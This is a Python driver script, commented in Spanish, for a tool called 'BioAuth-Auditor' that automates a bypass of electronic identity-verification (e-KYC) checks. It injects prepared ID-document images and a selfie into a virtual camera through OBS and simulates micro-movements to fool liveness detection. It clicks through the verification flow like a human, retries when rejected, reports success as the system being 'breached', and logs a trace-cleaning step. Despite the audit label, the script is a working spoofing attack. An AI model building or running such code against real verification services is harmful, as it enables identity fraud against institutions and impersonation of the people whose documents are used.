import time
import logging
import argparse
import sys
from rich.console import Console
from rich.logging import RichHandler

from drivers.browser import SecureBrowser
from drivers.obs_injector import MediaInjector

from config import settings

# Configuración de Logs
logging.basicConfig(
    level="INFO",
    format="%(message)s",
    datefmt="[%X]",
    handlers=[RichHandler(rich_tracebacks=True)]
)
logger = logging.getLogger("BioAuth-Core")
console = Console()

def run_audit_sequence(headless=False):
    """
    Ejecuta la secuencia completa con BUCLES DE REINTENTO en todas las fases.
    """
    console.rule("[bold red]INICIANDO PROTOCOLO BIOAUTH-AUDITOR[/bold red]")
    
    # 1. INICIALIZACIÓN
    logger.info("Cargando módulos...")
    try:
        injector = MediaInjector(
            host=settings.OBS_HOST, 
            port=settings.OBS_PORT, 
            password=settings.OBS_PASSWORD, 
            scene_name=settings.OBS_SCENE_NAME
        )
        injector.connect()
        injector.start_virtual_cam()
    except Exception as e:
        logger.critical(f"[OBS] Fallo: {e}")
        sys.exit(1)

    browser = SecureBrowser(headless=headless)
    if not browser.start():
        sys.exit(1)

    try:
        # 2. INICIO
        logger.info(f"Adquiriendo objetivo: {settings.TARGET_URL}")
        browser.navigate_to(settings.TARGET_URL)
        
        # Aceptar términos
        browser.human_click("#termsCheck")
        time.sleep(0.5)
        browser.human_click("#startBtn")
        
        # --- CONFIGURACIÓN DE REINTENTOS ---
        MAX_RETRIES = 3

        # ==============================================================================
        # FASE 1: DOCUMENTO FRONTAL
        # ==============================================================================
        console.rule("[bold blue]FASE 1: DOCUMENTO FRONTAL[/bold blue]")
        if not browser.wait_for_url_contains("/step/front"):
            raise Exception("No se cargó el Paso 1")

        injector.load_identity(settings.OBS_SOURCES["front"])
        
        # --- FIX: ESPERA DE CARGA DE IA ---
        logger.info("Esperando inicialización de motores IA en cliente...")
        time.sleep(5)  # Damos 5s para que el botón pase de "Cargando" a "Escanear"
        
        phase1_success = False
        for attempt in range(1, MAX_RETRIES + 1):
            logger.info(f"Intento de captura frontal #{attempt}/{MAX_RETRIES}")
            
            # Ahora es seguro hacer click
            if browser.human_click(".btn-camera", description="Escanear Documento"):
                # Esperamos OCR (Tesseract + FaceAPI pueden tardar)
                time.sleep(8) 
                
                # Verificamos resultado
                if browser.human_click(".btn-check", description="Confirmar Frontal"):
                    logger.info("✅ Documento frontal aceptado.")
                    phase1_success = True
                    break 
                elif browser.human_click("#retryBtn", description="Reintentar Frontal"):
                    logger.warning(f"⚠️ Intento #{attempt} rechazado por validación.")
                    time.sleep(2) 
                    continue
            
            # Si falló el click inicial o algo raro pasó
            logger.warning("Elemento no interactuable o estado desconocido. Refrescando...")
            browser.driver.refresh()
            time.sleep(5) # Esperar recarga + carga de IA de nuevo

        if not phase1_success:
            logger.critical("❌ FASE 1 FALLIDA: No se pudo validar el documento.")
            raise Exception("Auditoría detenida.")

        # ==============================================================================
        # FASE 2: DOCUMENTO TRASERO (Con Bucle de Reintento)
        # ==============================================================================
        console.rule("[bold blue]FASE 2: DOCUMENTO TRASERO[/bold blue]")
        
        # Espera crítica aumentada
        if not browser.wait_for_url_contains("/step/back", timeout=settings.BROWSER_TIMEOUT):
            raise Exception("El sistema no avanzó al Paso 2 (Timeout)")
            
        injector.load_identity(settings.OBS_SOURCES["back"])
        
        # Bucle de intentos para Trasera
        for attempt in range(1, MAX_RETRIES + 1):
            logger.info(f"Intento de captura trasera #{attempt}")
            
            browser.human_click(".btn-camera", description="Escanear Reverso")
            time.sleep(4)
            
            if browser.human_click(".btn-check", description="Confirmar Trasera"):
                logger.info("✅ Documento trasero aceptado.")
                break
            elif browser.human_click("#retryBtn", description="Reintentar Trasera"):
                logger.warning("⚠️ Reverso rechazado. Reintentando...")
                time.sleep(2)
                continue
            else:
                logger.warning("Estado desconocido en Trasera.")
                browser.driver.refresh()
                time.sleep(2)

        # ==============================================================================
        # FASE 3: SELFIE
        # ==============================================================================
        console.rule("[bold yellow]FASE 3: PRUEBA DE VIDA (LIVENESS)[/bold yellow]")
        
        if not browser.wait_for_url_contains("/step/selfie", timeout=settings.BROWSER_TIMEOUT):
            raise Exception("El sistema no avanzó al Paso 3 (Timeout)")

        injector.load_identity(settings.OBS_SOURCES["selfie"])
        
        for attempt in range(1, settings.MAX_LIVENESS_RETRIES + 1):
            logger.info(f"Intento de validación biométrica #{attempt}")
            
            logger.warning(f">>> ACTIVANDO MOTOR DE LIVENESS (Intensidad dinámica) <<<")
            injector.simulate_micro_movements(
                settings.OBS_SOURCES["selfie"], 
                duration=settings.LIVENESS_DURATION, 
                intensity=settings.LIVENESS_INTENSITY
            )
            
            browser.human_click(".btn-camera", description="Iniciar Escaneo Facial")
            time.sleep(4) 
            
            if browser.human_click(".btn-check", description="Confirmar Identidad"):
                logger.info("✅ Validación biométrica superada.")
                break 
            elif browser.human_click("#retryBtn", description="Reintentar Selfie"):
                logger.warning("⚠️ Biometría fallida. Reintentando...")
                time.sleep(2)
                continue

        # --- VERIFICACIÓN FINAL ---
        console.rule("[bold green]RESULTADO DE AUDITORÍA[/bold green]")
        time.sleep(3)
        current_url = browser.get_current_url()
        
        if "custom-success" in current_url:
            console.print("[bold green]✅ ÉXITO: EL SISTEMA HA SIDO VULNERADO (Validación Aprobada)[/bold green]")
        elif "custom-error" in current_url:
            console.print("[bold red]❌ FALLO: El sistema rechazó la identidad (Error Page).[/bold red]")
        else:
            console.print(f"[bold yellow]⚠️ RESULTADO INCIERTO: URL final -> {current_url}[/bold yellow]")

    except Exception as e:
        logger.error(f"Error en tiempo de ejecución: {e}")
    finally:
        logger.info("Limpiando rastros...")
        injector.disconnect()
        browser.quit()

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="BioAuth-Auditor: E-KYC Stress Testing Framework")
    parser.add_argument("--headless", action="store_true", help="Ejecutar navegador en modo invisible")
    args = parser.parse_args()
    
    run_audit_sequence(headless=args.headless)